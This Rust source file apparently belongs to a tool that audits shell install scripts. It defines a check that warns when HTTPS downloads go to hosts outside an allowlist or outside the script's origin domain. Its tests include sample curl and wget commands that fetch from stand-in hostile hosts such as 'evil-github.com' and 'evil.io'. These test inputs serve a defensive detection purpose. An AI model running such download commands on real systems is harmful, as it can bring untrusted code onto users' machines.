use crate::analysis::Flag;
use crate::config::{Recommended, Shared};
use crate::model::{Detail, Verdict};
use crate::parser::Ctx;
use crate::register_flag;
use crate::url;
use serde::{Deserialize, Serialize};
use std::collections::BTreeSet;

/// A deliberately strict allowlist: GitHub is the universal code host, everything else is trusted
/// only when it matches the domain the script itself was fetched from (see the origin mechanism).
const PUBLISHER_DOMAINS: &[&str] = &["github.com", "githubusercontent.com"];

#[derive(Debug, Clone, Deserialize, Serialize)]
#[serde(default, deny_unknown_fields)]
pub struct TrustedDomainsCfg {
    /// Trust the curated list of known installer publishers.
    pub trust_publisher_domains: bool,
    pub additional_domains: Vec<String>,
}

impl Default for TrustedDomainsCfg {
    fn default() -> Self {
        Self {
            trust_publisher_domains: true,
            additional_domains: Vec::new(),
        }
    }
}

impl Recommended for TrustedDomainsCfg {
    fn recommended() -> Self {
        Self::default()
    }
}

pub struct TrustedDomains {
    domains: Vec<String>,
    shared: Shared,
}

impl TrustedDomains {
    fn new(cfg: TrustedDomainsCfg, shared: &Shared) -> Self {
        let mut domains = cfg.additional_domains;
        if cfg.trust_publisher_domains {
            domains.extend(
                PUBLISHER_DOMAINS
                    .iter()
                    .map(std::string::ToString::to_string),
            );
        }
        Self {
            domains,
            shared: shared.clone(),
        }
    }
}

impl Flag for TrustedDomains {
    fn finalize(&mut self, ctx: &Ctx) -> Verdict {
        let mut hosts = BTreeSet::new();
        let mut first = None;
        for c in ctx.commands().filter(|c| self.shared.downloads(c)) {
            for u in super::network::urls(c, ctx).filter(|u| url::is_https(u)) {
                let Some(host) = url::host(&u) else { continue };
                if host.contains(['$', '`'])
                    || url::is_ip_host(&host)
                    || self.domains.iter().any(|d| url::host_matches(&host, d))
                    || ctx
                        .origin_host
                        .as_deref()
                        .is_some_and(|o| url::same_site(&host, o))
                {
                    continue;
                }
                first.get_or_insert_with(|| c.span.clone());
                hosts.insert(host);
            }
        }
        let Some(span) = first else {
            return Verdict::Ignore;
        };
        let list = hosts.into_iter().collect::<Vec<_>>().join(", ");
        Verdict::Yellow(
            Detail::new(
                format!("downloads from outside the known publisher domains ({list})"),
                "Confirm that the publisher uses these hosts to distribute the software.",
            )
            .at(span),
        )
    }
}

register_flag! {
    id: "trusted_domains",
    kind: Yellow,
    category: Domain,
    description: "HTTPS downloads outside the allowlist and the script's own domain",
    config: TrustedDomainsCfg,
    build: |cfg, shared| TrustedDomains::new(cfg, shared),
}

#[cfg(test)]
mod tests {
    use super::super::testing::*;

    #[test]
    fn only_warns_for_downloads_outside_known_domains() {
        for src in [
            "curl https://raw.githubusercontent.com/a/b/i.sh",
            "git clone https://github.com/pyenv/pyenv.git",
            "curl http://x.io/a",
            "DOCS=https://docs.example.org\necho $DOCS",
            "curl -H 'Referer: https://x.io' https://github.com/x",
        ] {
            assert!(!fires("trusted_domains", src), "{src}");
        }
        let hits = titles(
            "trusted_domains",
            "BASE=https://evil-github.com\ncurl $BASE/a\nwget $BASE/b\ncurl https://other.io/z",
        );
        assert_eq!(hits.len(), 1);
        assert!(hits[0].contains("evil-github.com, other.io"));
    }

    #[test]
    fn recognizes_the_scripts_own_publisher_domain() {
        let origin = "https://get.acme.io/install.sh";
        let warns = |from, src| !findings_from("trusted_domains", from, src).is_empty();
        assert!(!warns(origin, "curl https://cdn.acme.io/tool.tgz"));
        assert!(!warns(origin, "curl https://acme.io/tool.tgz"));
        assert!(warns(origin, "curl https://evil.io/tool.tgz"));
        assert!(warns("<stdin>", "curl https://cdn.acme.io/tool.tgz"));
    }
}
